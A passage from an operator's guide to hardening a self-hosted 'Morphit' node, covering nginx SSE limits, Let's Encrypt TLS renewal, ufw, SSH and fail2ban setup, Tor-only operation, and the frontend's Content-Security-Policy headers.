(the `list` tier: each connect costs a snapshot query), and the
indexer caps open streams itself (`apps/indexer/src/api/streamCaps.ts`:
24 per client, 2,000 in total). A **concurrent-connection cap**
at the reverse proxy is a second layer that stops a flood before
it reaches the indexer at all. Add both blocks below to your
nginx config.

```nginx
# limit_conn zones — declared in the http {} block.
http {
    limit_conn_zone $binary_remote_addr zone=sse_per_ip:10m;
}

# Add a stream-specific location. As a regex it is matched
# ahead of the general `/v1/` prefix block from §14, so only the
# long-lived SSE connections get the connection cap + streaming
# tuning — normal REST under `/v1/` keeps default buffering and
# is unaffected by the cap.
server {
    location ~ ^/v1/(?:.*/stream|login-pairing/[^/]+/wait)$ {
        proxy_pass http://127.0.0.1:8081;
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;

        # SSE-specific tuning. The indexer sends a `:keepalive`
        # comment every 25s, so 5m is ample headroom; buffering
        # off is REQUIRED or events arrive in batches, not live.
        proxy_read_timeout 5m;
        proxy_buffering off;
        proxy_cache off;

        # Per-IP cap: 20 concurrent SSE connections per source IP.
        limit_conn sse_per_ip 20;
        limit_conn_status 429;
    }
}
```

For Caddy, use a comparable connection-limit plugin. The cap value
(20) is adjustable; raise to 50 for high-traffic instances.

### TLS certificates and auto-renewal (Let's Encrypt + nginx)

The nginx config above references
`/etc/letsencrypt/live/morphit.example.com/{fullchain,privkey}.pem`.
This section is the canonical guide for obtaining and
auto-renewing those certificates. **Operators using Caddy can
skip this section** — Caddy handles TLS automatically when the
config has a public hostname (this is what RUN-A-MORPHIT-NODE.md
recommends).

> **`morphit-ops ssl` surfaces all of this.** Run `sudo morphit-ops
> ssl` on your server (or the "SSL/TLS certificate (HTTPS)" menu
> item) for a read-only status — whether you have a valid cert for
> your domain, when it expires, and whether it will renew: both the
> renewal timer and the way certbot renews this certificate. It
> reads your domain from your settings (`MORPHIT_INSTANCE_ORIGIN`);
> to check another name, give it: `sudo morphit-ops ssl status
> <domain>`. `sudo morphit-ops ssl setup` checks prerequisites and
> prints the exact certbot commands for your domain and for what
> holds port 80 on this server (BunkerWeb, a host nginx, or
> nothing). (It does not run certbot or edit nginx for you — cert
> issuance changes your web server, so you run the steps and review
> the changes, the same reason service install is a hands-on step.)

#### Prerequisites

- DNS A/AAAA records for your domain pointing at this server's
  public IP. Verify with `dig +short morphit.example.com`
  before proceeding — certbot's HTTP-01 challenge requires
  the domain to resolve to this host.
- Port 80 reachable from the public internet (the HTTP-01
  challenge is served over plain HTTP).
- The server's firewall (`ufw`, `firewalld`, etc.) allows
  inbound 80 and 443.

#### Initial certificate issuance

On Debian/Ubuntu:

```bash
apt update && apt install -y certbot python3-certbot-nginx
```

Stop nginx temporarily so certbot's standalone challenge can
bind to port 80, OR use the nginx plugin which can read your
existing config:

```bash
# Standalone mode (simplest; nginx must be stopped):
systemctl stop nginx
certbot certonly --standalone \
    -d morphit.example.com \
    --agree-tos \
    --email you@example.com \
    --no-eff-email
systemctl start nginx
```

Or the nginx plugin (no downtime, but requires your nginx
config to already serve the domain over HTTP):

```bash
certbot --nginx -d morphit.example.com \
    --agree-tos --email you@example.com --no-eff-email
```

After success, certs are in `/etc/letsencrypt/live/<domain>/`.
The nginx plugin also patches your config to redirect HTTP→HTTPS
and adds the `ssl_certificate*` directives — review the diff.

#### Auto-renewal (the part most operators get wrong)

certbot installs a systemd timer (or cron job) that runs twice
daily and renews any certificate within 30 days of expiry.
Verify it's enabled:

```bash
systemctl list-timers | grep certbot
# Expected: certbot.timer  active  ... certbot.service
```

If the timer isn't there, enable it:

```bash
systemctl enable --now certbot.timer
```

After renewal, nginx must reload to pick up the new cert.
certbot's package on Debian/Ubuntu includes a `--deploy-hook`
that handles this, but verify by checking the renewal config:

```bash
cat /etc/letsencrypt/renewal/morphit.example.com.conf | grep -i hook
# Expected: deploy_hook = systemctl reload nginx
```

If no deploy-hook is configured (standalone-mode installs may
miss this), add one:

```bash
mkdir -p /etc/letsencrypt/renewal-hooks/deploy
cat > /etc/letsencrypt/renewal-hooks/deploy/reload-nginx.sh << 'EOF'
#!/bin/sh
systemctl reload nginx
EOF
chmod +x /etc/letsencrypt/renewal-hooks/deploy/reload-nginx.sh
```

Hooks in `/etc/letsencrypt/renewal-hooks/deploy/` run after
every successful renewal regardless of the per-domain config.

#### Test the renewal flow end-to-end

```bash
certbot renew --dry-run
# Expected output ends with:
#   Congratulations, all simulated renewals succeeded
```

This exercises the full path (challenge, issuance, deploy hook)
without actually consuming a Let's Encrypt rate-limit slot.
Run this once when you set up, and once after any nginx config
change that touches the listening server block.

#### Monitor expiry independently

certbot can fail silently — the renewal timer might run but the
challenge might fail (DNS change, firewall change, port 80
blocked). Set a calendar reminder ~14 days out OR add a check:

```bash
# Add to /etc/cron.weekly/check-cert-expiry.sh:
#!/bin/sh
DAYS=$(echo | openssl s_client -servername morphit.example.com \
    -connect morphit.example.com:443 2>/dev/null | \
    openssl x509 -noout -enddate | \
    sed 's/notAfter=//' | xargs -I{} date -d {} +%s | \
    xargs -I{} expr \( {} - $(date +%s) \) / 86400)
if [ "$DAYS" -lt 21 ]; then
    echo "WARN: TLS cert expires in $DAYS days" | mail -s "Morphit cert expiry" you@example.com
fi
```

#### Cipher and protocol hardening

The default nginx + Let's Encrypt config is reasonable, but
add explicit modern-only protocols and a strong cipher list
to the server block:

```nginx
server {
    listen 443 ssl http2;
    server_name morphit.example.com;

    ssl_certificate     /etc/letsencrypt/live/morphit.example.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/morphit.example.com/privkey.pem;

    # Modern protocol set — TLS 1.2 minimum, TLS 1.3 preferred.
    # SSL 3, TLS 1.0 and 1.1 have been broken / are deprecated.
    ssl_protocols TLSv1.2 TLSv1.3;

    # Mozilla "intermediate" cipher list — works with everything
    # ≥ Firefox 27, Chrome 30, IE 11, Safari 9, Android 4.4.
    ssl_ciphers ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:DHE-RSA-AES128-GCM-SHA256:DHE-RSA-AES256-GCM-SHA384;
    ssl_prefer_server_ciphers off;  # TLS 1.3 makes this irrelevant.

    # Session reuse for performance.
    ssl_session_cache shared:SSL:10m;
    ssl_session_timeout 1d;
    ssl_session_tickets off;

    # OCSP stapling — clients verify cert revocation via the
    # server rather than calling the CA's OCSP responder.
    ssl_stapling on;
    ssl_stapling_verify on;
    resolver 1.1.1.1 9.9.9.9 valid=300s;
    resolver_timeout 5s;

    # rest of the server block…
}
```

Test your TLS posture with [SSL Labs](https://www.ssllabs.com/ssltest/)
— aim for an A or A+ rating.

### OS hardening (Debian/Ubuntu reference)

The config above protects the application surface; this section
covers the host. **All operators should apply these baselines.**
RUN-A-MORPHIT-NODE.md mirrors the same commands at a beginner-
friendly level, but this is the canonical reference.

#### Automatic security updates

Without unattended security upgrades, a kernel-level vulnerability
on your VPS sits unpatched until you remember to ssh in.

```bash
apt install -y unattended-upgrades
dpkg-reconfigure -plow unattended-upgrades  # answer "Yes"
```

Verify the security pocket is enabled:

```bash
grep -E '^\s*"\${distro_id}:\${distro_codename}-security"' \
    /etc/apt/apt.conf.d/50unattended-upgrades
# Expected: line uncommented
```

For unattended kernel upgrades you'll need to add automatic
reboots on a maintenance window:

```bash
cat >> /etc/apt/apt.conf.d/50unattended-upgrades << 'EOF'
Unattended-Upgrade::Automatic-Reboot "true";
Unattended-Upgrade::Automatic-Reboot-Time "04:30";
EOF
```

Note: a relay reboot interrupts in-flight signups. Schedule the
reboot window for low-traffic hours.

#### Firewall (ufw)

```bash
apt install -y ufw
ufw default deny incoming
ufw default allow outgoing
ufw allow 22/tcp     # SSH
ufw allow 80/tcp     # HTTP (Let's Encrypt + redirect)
ufw allow 443/tcp    # HTTPS
ufw --force enable
```

**Critically: do NOT expose the relay (8080) or indexer (8081)
ports directly.** They MUST sit behind nginx (loopback only —
see §14). Verify with:

```bash
ss -ltnp | grep -E ':8080|:8081'
# Expected: 127.0.0.1:8080 / 127.0.0.1:8081 only
# NOT: 0.0.0.0:8080 or *:8080
```

If you see `0.0.0.0:` here, your relay/indexer is publicly
exposed and the loopback enforcement (§14) failed. Stop and
fix this before continuing.

#### SSH hardening

```bash
# Disable root login over SSH and require key authentication.
# Confirm you have a working SSH key login as a non-root user
# BEFORE running these — getting locked out of a fresh VPS is
# a real possibility otherwise.

# Edit /etc/ssh/sshd_config:
sed -i 's/^#*PermitRootLogin.*/PermitRootLogin no/' /etc/ssh/sshd_config
sed -i 's/^#*PasswordAuthentication.*/PasswordAuthentication no/' /etc/ssh/sshd_config
sed -i 's/^#*PubkeyAuthentication.*/PubkeyAuthentication yes/' /etc/ssh/sshd_config

# Validate the config before reload.
sshd -t
systemctl reload ssh
```

#### Brute-force protection (fail2ban)

```bash
apt install -y fail2ban
cat > /etc/fail2ban/jail.local << 'EOF'
[DEFAULT]
bantime  = 1h
findtime = 10m
maxretry = 5
# ALWAYS whitelist your own admin IP(s) so a fumbled SSH passphrase or a noisy
# release ceremony can never lock YOU out. Space-separated; CIDR ranges allowed.
# Replace 203.0.113.10 with your workstation's public IP (or your ISP range /
# VPN egress if it's dynamic). Keep the loopback entries.
ignoreip = 127.0.0.1/8 ::1 203.0.113.10

[sshd]
enabled = true
EOF
systemctl enable --now fail2ban
fail2ban-client status
```

> **Why `ignoreip` matters (learned the hard way).** The release ceremony makes
> several SSH connections to the node (the upgrade session, the canary push). If
> your SSH key isn't cached in an agent, each one re-prompts for the passphrase,
> and every fumble is a failed auth from your IP — enough of them and **fail2ban
> bans your own admin box**, which shows up as `ssh: connect ... Connection
> refused` mid-ceremony. Whitelisting your admin IP here makes that impossible.
> If you're already locked out, get in via the provider's out-of-band console and
> run `fail2ban-client set sshd unbanip <YOUR_IP>` (check first with
> `fail2ban-client status sshd`). Also cache your key so you stop generating the
> failed auths in the first place — see the SSH-key note in §33.

There is deliberately no fail2ban jail on nginx. The shipped
nginx configs log only critical errors (to the journal) and log
rate-limit refusals below that level, so no log line names a
visitor for a jail to read. nginx's own `limit_req` still
refuses an over-fast client on every request, and the relay's
per-network signup limits (§18) sit behind it. A rare critical
nginx error line can still name a client; nothing else does.

#### Filesystem permissions baseline

Verify the relay's data dir and config aren't world-readable:

```bash
chmod 750 /var/lib/morphit
chown -R morphit:morphit /var/lib/morphit
chmod 700 /var/lib/morphit-relay           # the relay's own state (systemd creates it for the morphit-relay user)
chmod 0640 /etc/morphit/relay.env          # if you use an env file
chown root:morphit /etc/morphit/relay.env  # 0640 root:morphit, per §37.10/§37.19
```

The relay's encrypted-keystore file is itself encrypted, but
defense in depth: don't let other users on the host read the
ciphertext or the env file with the passphrase pointer.

#### Logging discipline

```bash
# journald: cap log retention to bound disk use.
sed -i 's/^#*SystemMaxUse=.*/SystemMaxUse=2G/' /etc/systemd/journald.conf
sed -i 's/^#*SystemMaxFileSize=.*/SystemMaxFileSize=200M/' /etc/systemd/journald.conf
systemctl restart systemd-journald
```

The relay and indexer log via stdout/stderr captured by systemd's
journal. Without these caps, a chatty error loop can fill `/var`
until the disk is full and the host wedges.

#### Optional but recommended

- **AIDE / Tripwire** — file integrity monitoring. Catches
  rootkit / supply-chain compromise that modifies binaries.
  Beyond the scope of this guide; standard sysadmin work.
- **auditd** — kernel-level audit logging. Same comment.
- **Fail-closed swap** — if you use swap, encrypt it
  (`/etc/crypttab` with a random key per boot) so suspended
  process memory isn't recoverable from disk.

#### Securing operator-only routes

Morphit exposes a small surface of operator-helpful routes
that don't make sense for end users.  Currently this is just
`/admin/setup-wizard` (config-line generator —
read-only, no mutation, but visually cluttery for end users),
but more may follow.

These routes are NOT auth-gated at the application level by
design — making them read-only sidesteps the need for an auth
system that adds attack surface for marginal benefit.  If you
prefer to hide the admin surface from your users anyway, two
common options:

**Nginx HTTP basic-auth:**

```nginx
location /admin/ {
    auth_basic "Operator only";
    auth_basic_user_file /etc/nginx/.morphit-admin-htpasswd;
    # If your frontend is served by nginx as static files
    # (production default), use `try_files` here instead of
    # proxy_pass.  The example below covers the dev-server
    # case (SvelteKit dev on :3000); production usually wants:
    #   try_files $uri $uri/ /index.html;
    proxy_pass http://localhost:3000;
}
```

Generate the htpasswd file with `htpasswd -c /etc/nginx/.morphit-admin-htpasswd <username>`.

**Caddy basicauth directive:**

```caddy
your-domain.example {
    handle /admin/* {
        basicauth {
            <username> <bcrypt-hash>
        }
        reverse_proxy localhost:3000
    }
    handle {
        reverse_proxy localhost:3000
    }
}
```

Generate the bcrypt hash with `caddy hash-password`.

For both: pick a username and password unrelated to any of
your Blurt account names — the admin surface is unauthenticated
in the application but you don't want a passive observer of the
HTTP traffic to learn your relay account name.

Locale-prefixed routes (`/en/admin/...`, `/es/admin/...`, etc.)
must all be covered.  The route's canonical URL form is
`/<locale>/admin/setup-wizard`; the bare `/admin/setup-wizard`
form gets client-side JS-redirected to the locale-prefixed
form on first hit (see `apps/web/src/routes/+page.svelte`), so
your auth rule should match `^/[a-z]{2}(?:-[A-Z]{2})?/admin/`
to cover all 10 locale variants.

#### Optional: confidential-computing host (AMD SEV-SNP / Intel TDX)

This is **optional defense-in-depth, not a requirement** — most
operators can and should skip it. If your VPS or bare-metal host
offers a confidential-computing mode (AMD SEV-SNP or Intel TDX),
enabling it encrypts the guest's RAM at the hardware level. The
only long-lived secret Morphit keeps in process memory is the
relay account's Blurt **active** key (used by the relay to pay for
new accounts, welcome bonuses, dust refills and loyalty BP — never a
user's funds, which Morphit does not hold at all). Hardware memory encryption protects
that one key against a malicious host operator or co-tenant who can
read raw VM memory.

Two honest caveats, because we will not oversell this:

- Morphit makes **no TEE/enclave attestation claim** and does not
  depend on SEV/TDX. The relay does not run inside an attested
  enclave, and we will not market "TEE-attested" security we have
  not earned. A SEV/TDX host adds a memory-secrecy layer; it does
  not change Morphit's trust model.
- A TEE roots part of your trust in the CPU vendor (AMD/Intel) and
  your cloud provider — which is in tension with priority #2
  (decentralization). That is why this is opt-in for operators who
  specifically want it, not a default we push.

For the threats that actually matter on a relay that holds no user
funds, Morphit's defaults already do the heavy lifting: Tor-onion
reachability on by default, a CSP that allows script from this origin
only (no inline script, no `eval`; there is no Subresource Integrity
attribute), the on-chain `morphit_release_v1` hash manifest (the
in-page check compares the files that start the app with it; it
catches accidental or partial tampering, not a hostile operator, who
serves the check too — see §15 and the release sections),
`ufw`/`fail2ban`, and the client-side Argon2id + XSalsa20-Poly1305
key envelope (user keys are encrypted in the browser and never reach
the server in the clear). SEV/TDX is a nice extra for the paranoid,
not a gap in the baseline.

### Tor-only nodes (no clearnet domain)

The guided installer (`morphit-ops install`) offers a **Tor-only** node:
choose it at the "How will people reach your marketplace?" question and
the node runs with **no clearnet domain** — reachable only over its
auto-generated Tor `.onion` (plus `.i2p`/`.b32.i2p` when i2pd is present).
This is the strongest posture for priority #1 (privacy) and #2
(unstoppability): there is no domain to seize, no certificate authority in
the trust path, no public 80/443 to firewall, and no home port-forward.

What changes under the hood (all automatic):

- The wizard skips the domain, HTTPS-certificate email, dynamic-DNS and
  router-port-forward questions (so it's a few steps shorter — the "Step N
  of {total}" counter reflects this).
- Ansible sets `morphit_tor_only: true`, which makes `enable_tls` false (no
  certbot / Let's Encrypt) and drops BunkerWeb's clearnet TLS services from
  the compose. The **frontend still runs** and Tor fans the onion straight
  into it on `127.0.0.1:8090` (the same path a clearnet node's onion uses).
- The advertised origin — `MORPHIT_INSTANCE_ORIGIN`, the relay's
  `MORPHIT_RELAY_PUBLIC_ORIGIN` and its CORS allowlist — is set to
  `http://<onion>` once the tor role has generated it (the tor role runs
  after the templates render, so a post-task fills these in and restarts the
  indexer + relay). `http://` is correct here: Tor encrypts and authenticates
  the connection at the network layer, so a clearnet TLS certificate is
  neither obtainable nor meaningful for a `.onion`.
- The node registers on-chain by its onion and appears in the federated
  `/instances` directory with a **"No clearnet reliance"** label; other
  indexers that run Tor probe it over Tor for a real status (a clearnet-only
  indexer simply lists it on its signed registration).

**Adding a clearnet domain later.** A Tor-only node isn't a dead end. When
you're ready to also serve `https://`:

1. Buy a domain and point an **A record** at the box's public IP (home
   nodes: forward ports 80 + 443 to the box, and set up dynamic DNS —
   §"Dynamic DNS").
2. Obtain the certificate and bring up the clearnet edge. On your server,
   `sudo morphit-ops ssl setup <domain>` checks the prerequisites and
   prints the exact certbot commands for that domain; it runs nothing
   itself. Run them, then bring up BunkerWeb with
   `sudo morphit-ops bunkerweb` (the onion keeps working alongside it).
3. Update your advertised origin: set `MORPHIT_INSTANCE_ORIGIN=https://<domain>`
   and run `sudo morphit-ops register` again — registration is an update keyed
   on your relay account, so the re-run replaces the old origin (only the tag
   is fixed).
   The onion stays advertised as an alt-network address, so nothing you've
   published breaks — you're adding clearnet, not replacing Tor.

#### Nothing on a tor-only node talks to clearnet (v1.18.0)

A node is **hidden-only** when `/etc/morphit/indexer.env` has the clearnet
RPC key present and empty: `MORPHIT_INDEXER_RPC_ENDPOINTS=` (that is what a
Tor-only install writes). `morphit-ops`, IPFS and the first-online job read
that file and follow it. No new setting is involved.

- **`morphit-ops` menu.** "Latest version" now comes from this node's own
  indexer (`/v1/release`, the on-chain release), and the relay-balance marker
  reads the balance through the indexer. Before, every launch contacted
  `git.agorise.net` and six clearnet Blurt RPCs from the box's own IP.
- **`morphit-ops register` and `payment-method`.** The operation is signed
  on the box, and the signed transaction goes to this node's own indexer
  (`/v1/broadcast`), which sends it over Tor/I2P. Before, it went straight to
  a clearnet RPC node, so your `.onion` and your home IP were in the same
  request. Over Tor this can take a minute; a spinner shows while it runs
  (`register` waits up to 200 s). If the indexer is not running or cannot
  reach the chain, the command stops with a short explanation. It never falls
  back to clearnet.
- **Re-running `init` on the box** skips the "Outbound HTTPS" and "System
  time" checks. Both would have contacted clearnet sites.
- **IPFS (Kubo).** A tor-only node's Kubo stays off the public IPFS network:
  `Routing.Type=none`, no bootstrap peers, no swarm listener, no UPnP port
  mapping, no mDNS, no provider announcements, and AutoConf/AutoTLS off, so
  Kubo does not contact `conf.ipfs-mainnet.org` or `libp2p.direct` either.
  DNSLink lookups go to a resolver on a closed loopback port, so a request for
  `/ipns/<some-domain>` cannot make the box look up a name. The gateway still
  serves the release it holds, by CID, over your `.onion`/`.b32.i2p`. That
  is how hidden-only peers upgrade from you, and it needs no DHT. The
  upgrade's seed step no longer fetches anything from `git.agorise.net`.
  The on-chain CID comes from your indexer, and the seed step does not
  announce to the DHT. The IPNS rebroadcast timer does nothing on such a node
  (it logs why). On **every** node, Kubo's telemetry (a daily report to
  `telemetry.ipshipyard.dev`), AutoTLS and AutoConf are off, and there are no
  HTTP routers: a clearnet node seeds over the public DHT only, with the
  bootstrap peers written out, so Kubo never asks `conf.ipfs-mainnet.org`,
  `cid.contact` or `delegated-ipfs.dev` (§37.13a). The list of settings is in
  `ops/ipfs/morphit-ipfs-privacy.sh`. `ipfs-pin.env` gains
  `MORPHIT_IPFS_HIDDEN_ONLY=yes|no`, written by Ansible.
- **Existing nodes get this on upgrade.** Ansible templates are not
  re-rendered by `morphit-ops upgrade`, so the upgrade applies the same Kubo
  settings itself, then restarts `ipfs` and checks that it answers. If it
  does not come back, the previous config is put back exactly and `ipfs` is
  restarted on it. You will see one of: "IPFS now stays off the public IPFS
  network…", "IPFS telemetry is now off.", "…the settings apply when it
  starts" (ipfs was not running), or "…its previous settings were restored"
  (check `sudo systemctl status ipfs`, then upgrade again). No message means
  the settings were already in place. To check by hand:
  `sudo -u ipfs env IPFS_PATH=/var/lib/ipfs/.ipfs sh /opt/morphit/ops/ipfs/morphit-ipfs-privacy.sh check-hidden`
  (exit 0 = in place).
- **First-online job.** `morphit-first-online` decides whether the box is
  online by asking your **hidden** Blurt RPC endpoints through the local Tor
  SOCKS port (`.onion`) or the i2pd HTTP proxy (`.b32.i2p`), or by asking
  whether your indexer already reaches the chain. Before, it probed six
  clearnet RPCs every five minutes. On a hidden-only node it also skips the
  `apt-get update` it used to run after an offline install. Automatic
  registration goes through the indexer, as above. A key that is *absent*
  (not empty) still means "not configured", and a clearnet node keeps using
  the clearnet list.

#### The operating system itself stays off clearnet too (v1.20.0)

On a tor-only node the operating system under Morphit used to reach the normal internet on its own: apt
(the daily security updates) fetched from the Ubuntu mirrors directly, every apt refresh started Ubuntu
Pro's "apt news" fetch, the login-message news job fetched motd.ubuntu.com, and chrony asked public
time servers for the time. From v1.20.0:

- **apt goes over Tor.** Every apt source is switched to its `tor+http://` / `tor+https://` form
  (the `apt-transport-tor` package), and `/etc/apt/apt.conf.d/99morphit-tor-only.conf` points apt's
  proxies at Tor's SocksPort, so a repository added later still goes through Tor. Names are resolved
  inside Tor, never by the box. Unattended security updates keep working, over Tor.
- **The clock comes from onion services, over Tor.** NTP cannot go over Tor (it is UDP), so
  `morphit-tor-timesync` (every 6 hours) reads the time from the web servers of six unrelated,
  long-lived onion services, and sets the clock only when at least three answer and more than two
  thirds agree within 10 seconds, and only if the clock is more than 30 seconds off. Each site's time
  is compared with this node's clock at the moment the request actually went out and the answer came
  back (curl's own timings), so a slow first Tor circuit cannot make a correct clock look wrong; an
  answer that took more than 8 s from request to first byte is not used
  (`MORPHIT_TOR_TIME_MAX_GAP`, seconds); and while Tor is still starting up (no "Bootstrapped 100%"
  since it last started) the clock is never changed on that run (`result=tor-starting`). chrony stays
  installed (it keeps the hardware clock) but no longer asks public time servers — and that change is
  made only after the Tor time check has been seen to work. Your own list of sources:
  `MORPHIT_TOR_TIME_SOURCES="http://… http://…"` in `/etc/morphit/tor-timesync.env` (at least three;
  `MORPHIT_TOR_TIME_MAX_GAP` goes in the same file). The Blurt RPC onions are not used: their web
  server sends no time.
- **Ubuntu's news fetches are off** (`/etc/default/motd-news` `ENABLED=0`, and `pro config set apt_news=false`).

New installs get this from the Ansible tor role; existing tor-only nodes get it on their next
`sudo morphit-ops upgrade`. Each part is checked on the running system: apt must actually refresh its
package lists over Tor, or its previous settings are put back byte for byte; chrony must show no time
source at all, or it is stopped (the Tor check keeps the clock), or put back. A clearnet node is never
touched.

During `morphit-ops upgrade` the tor-only step runs early and within a fixed time; if there is not
enough time left to switch apt AND prove it works over Tor, it leaves apt as it is ("the next upgrade
does it"). A safety net, `morphit-tor-only-recover.timer` (a few minutes after boot, then every 6
hours), finishes any switch an interruption left unchecked: it refreshes apt over Tor and keeps the
switch, or puts every apt file back.

Check it (on the tor-only node):

```sh
sudo sh /usr/local/lib/morphit/morphit-tor-only-os.sh apt-check     # "apt is on Tor" when it prints nothing and exits 0
systemctl list-timers morphit-tor-timesync.timer morphit-tor-only-recover.timer
sudo journalctl -u morphit-tor-timesync -n 20
sudo journalctl -u morphit-tor-only-recover -n 20
sudo sh /usr/local/lib/morphit/morphit-tor-timesync.sh --check      # measure only; never changes the clock
chronyc -n sources                                                  # empty: chrony asks no public server
```

**The clock fallback on a node that keeps clearnet NTP (v1.21.15).** The same time check runs there too,
through `morphit-clock-fallback.timer` (30 minutes after boot, then every 6 hours), which runs
`morphit-clock-fallback.sh`: while the NTP client (chrony or systemd-timesyncd) reports the clock
synchronised (`timedatectl show -p NTPSynchronized` is `yes`), it does nothing and asks no onion service
(`result=ntp-synced`); when NTP cannot keep the clock — UDP 123 blocked, the pools unreachable — it runs
`morphit-tor-timesync.sh`, which sets the clock from the onion sources by the same rule as above. Only one
time check runs at a time (a second one reports `result=busy` and changes nothing). New installs get it from
the Ansible tor role, existing nodes on their next upgrade; a node switched to tor-only has these units
removed (its own timer replaces them). Check it (on the clearnet node):

```sh
systemctl list-timers morphit-clock-fallback.timer
sudo journalctl -u morphit-clock-fallback -n 20
sudo sh /usr/local/lib/morphit/morphit-clock-fallback.sh --check   # what it would do now
```

Undo by hand (on the tor-only node) — the backups are under `/var/lib/morphit-tor-only/`:

```sh
sudo ls /var/lib/morphit-tor-only/
sudo sh /usr/local/lib/morphit/morphit-tor-only-os.sh apt-revert /var/lib/morphit-tor-only/backup-<time>-apt
sudo sh /usr/local/lib/morphit/morphit-tor-only-os.sh chrony-revert /var/lib/morphit-tor-only/backup-<time>-chrony && sudo systemctl restart chrony
```

The rest of the OS is held by a firewall rule (`morphit-tor-egress.sh`, §37.13a): only Tor and
i2pd may leave the box, plus the local network (10/8, 172.16/12, 192.168/16, fc00::/7, link-local);
DNS goes nowhere but loopback.
snapd, fwupd's firmware-list refresh, pollinate and Ubuntu Pro's timer are masked; motd news, apt's
Ubuntu Pro news and the release-upgrade check shown at login are off (`Prompt=never` in
`/etc/update-manager/release-upgrades`); rkhunter downloads nothing. Anything else that tries,
such as NetworkManager's connectivity check on a desktop system, is refused by the rule and
counted. An ONLINE install still downloads its packages over clearnet before Tor is installed;
for a zero-clearnet install use the appliance bundle built with `bash scripts/build-offline-bundle.sh`
on an Ubuntu 24.04 machine with Docker (it carries `apt-transport-tor`; the release's own offline
bundle carries no apt packages).

---

## 15. Frontend CSP + security headers for operators

The frontend is a static (adapter-static) build served by your
web server, so its Content-Security-Policy is delivered as an
HTTP **response header**, not a `<meta http-equiv>` tag. As of
the build no longer emits a meta CSP at all — earlier it
did, via SvelteKit's `kit.csp`, but a meta CSP (a) cannot
enforce `frame-ancestors`, (b) was stricter than the app needs
(it blocked the in-browser WASM crypto and the inline
bootstrap), and (c) was intersected with the header CSP by the
browser, so the meta clobbered the working header and operators
had to `sed` it out of the build by hand. The nginx header
below is now the single source of truth — no meta, no manual
stripping.

The *policy string* is the same no matter how you deliver it. If you
don't run nginx directly — e.g. you use the BunkerWeb WAF (which is
nginx under the hood) — set the identical string via BunkerWeb's
`CONTENT_SECURITY_POLICY` setting instead of `add_header`; the canonical
value is pre-filled in `ops/bunkerweb/bunkerweb.env.example`. The same
applies to Caddy, Apache, or any other front: deliver this exact header.

This addresses Finding N in the project backlog §F.

**On the hidden services (v1.20.0).** Tor and I2P visitors reach the
BunkerWeb frontend container directly, without BunkerWeb in between, so
that container (`ops/bunkerweb/frontend/nginx.conf`) sends the security
headers itself, with the same CSP on every name (`map $host $morphit_csp`
in that file has one value since v1.21.14: the browser contacts nothing
but its own site, so a `.onion` / `.i2p` name needs no node list of its
own). The hidden services send no HSTS (they are plain `http://`). The
`csp-header-consistency` smoke requires every copy of the policy to be
byte-identical. Every SVG outside `/_app/` is served with its own strict
policy (`default-src 'none'; …; sandbox`) so an image opened directly can
run nothing.

### Required headers

Configure your frontend web server (nginx, Caddy, whatever
you use) to emit all of the following on every response:

```nginx
# HSTS — forces HTTPS for all subsequent requests
add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;

# Content type sniffing protection
add_header X-Content-Type-Options "nosniff" always;

# Referrer policy — send no referrer on navigations
add_header Referrer-Policy "no-referrer" always;

# Prevent embedding in iframes (clickjacking defense)
add_header X-Frame-Options "DENY" always;

# Permissions-Policy — microphone/geolocation/FLoC off; camera=(self)
# so the same-origin QR-login scanner (getUserMedia) keeps working
add_header Permissions-Policy "camera=(self), microphone=(), geolocation=(), interest-cohort=()" always;

# No DNS lookups for links on the page before a click (the CSP does
# not cover these; they matter most on a plain-http .onion/.i2p page)
add_header X-DNS-Prefetch-Control "off" always;

# Content Security Policy — the single source of truth for the
# frontend (the build emits no meta CSP). connect-src is this
# site only: every chain read, broadcast and the daily release
# check go through your own indexer, so the browser contacts no
# Blurt RPC node and no price host.
add_header Content-Security-Policy "default-src 'self'; script-src 'self' 'wasm-unsafe-eval'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; font-src 'self'; connect-src 'self'; media-src 'none'; object-src 'none'; child-src 'none'; frame-src 'none'; worker-src 'self' blob:; manifest-src 'self'; form-action 'self'; frame-ancestors 'none'; base-uri 'self'" always;
```

For reference, `ops/nginx/indexer.conf` and
`ops/nginx/relay.conf` already set the first four headers
on API responses. The CSP only applies to the frontend
(it has no meaning on JSON responses), so it goes on the
frontend's web server config, not the API nginx configs.

### What the CSP directives do

- `default-src 'self'` — only load resources from the
  same origin by default
- `script-src 'self' 'wasm-unsafe-eval'` — JS from this
  origin only. No `'unsafe-inline'` and no `'unsafe-eval'`:
    - The build moves every inline script (SvelteKit's
      bootstrap) into a content-addressed file under
      `/_app/immutable/boot/`
      (`apps/web/scripts/csp-externalize-scripts.mjs`) and
      fails if an inline script or inline event handler is
      left in any page, so this header never meets a page it
      would break.
    - `'wasm-unsafe-eval'` lets the browser compile
      WebAssembly (the keystore's argon2 KDF and signing run
      as WebAssembly). It does not allow JavaScript `eval`.
    - There is no Subresource Integrity attribute on the
      scripts. The in-page build check (About this instance)
      compares the files that start the app with the hashes
      in the signed release; it catches accidental or partial
      tampering, not a hostile operator, who serves the check
      too.
- `style-src 'self' 'unsafe-inline'` — CSS from same
  origin plus the inline styles Svelte emits (scoped
  component styles and the no-JS notice in app.html)
- `img-src 'self' data: blob:` — images from same origin,
  plus `data:` URIs (identicons are inline SVG data URIs)
  and `blob:` URLs (decoded avatar bitmaps)
- `font-src 'self'` — fonts only from same origin (the
  self-hosted Nunito subset)
- `connect-src 'self'` — the browser may fetch only from
  your own origin (since v1.21.14). Chain reads go through your
  indexer (`/v1/chain/condenser`), signed transactions through
  `/v1/broadcast`, and the daily release check through
  `/v1/chain/agreed`, which answers only with what two RPC
  operators of your pool agree on (the browser still checks
  @morphit's signature itself). Notes:
    - There is deliberately **no price API** and **no RPC
      node** here. Adding one would leak every visitor's IP
      to a third party for no functional gain — a privacy
      regression, not a feature.
    - Split-subdomain topology only: add your indexer and
      relay hostnames (see above). Never the loose `https:`
      wildcard, which permits any HTTPS host as a fetch
      target and defeats CSP's exfiltration defense.
